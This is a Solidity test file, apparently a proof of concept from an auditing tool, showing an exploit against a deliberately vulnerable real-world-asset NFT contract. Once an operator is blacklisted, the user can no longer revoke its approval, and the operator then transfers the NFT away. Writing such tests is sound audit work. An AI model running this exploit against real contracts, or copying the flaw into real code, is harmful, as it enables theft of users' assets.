// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {VulnerableRWANFT} from "../src/VulnerableRWANFT.sol";

/// Minimal cheatcode interface — avoids a forge-std dependency so the PoC runs
/// with a bare `forge test`.
interface Vm {
    function prank(address) external;
    function expectRevert() external;
}

/// PoC convention used by RwasKILL:
///   A test named `test_<Bug>` PASSES when the vulnerability is demonstrated.
///   If the bug is absent (e.g. the contract is fixed), the test FAILS and the
///   finding is dropped. Verification, not assertion.
contract BlacklistTrapTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    VulnerableRWANFT nft;
    address admin = address(0xA11CE);
    address user = address(0xB0B);
    address operator = address(0x0DD);

    function setUp() public {
        vm.prank(admin);
        nft = new VulnerableRWANFT();

        vm.prank(admin);
        nft.mint(user, 1);
    }

    /// SK-01 / P-01a — inescapable blacklist (revocation blocked).
    function test_InescapableBlacklist() public {
        // 1. User approves operator while operator is in good standing.
        vm.prank(user);
        nft.setApprovalForAll(operator, true);
        assert(nft.isApprovedForAll(user, operator));

        // 2. Admin later blacklists the operator.
        vm.prank(admin);
        nft.setBlacklist(operator, true);

        // 3. User tries to revoke the approval — and CANNOT. The exploit:
        //    revocation reverts, so the operator stays approved.
        vm.prank(user);
        vm.expectRevert(); // <-- if this revert does not happen, the bug is absent
        nft.setApprovalForAll(operator, false);

        // 4. Invariant broken: "a user can always revoke an operator approval".
        //    The blacklisted operator remains approved and can move the NFT.
        assert(nft.isApprovedForAll(user, operator));

        vm.prank(operator);
        nft.transferFrom(user, operator, 1);
        assert(nft.ownerOf(1) == operator); // funds stolen despite "revocation"
    }
}
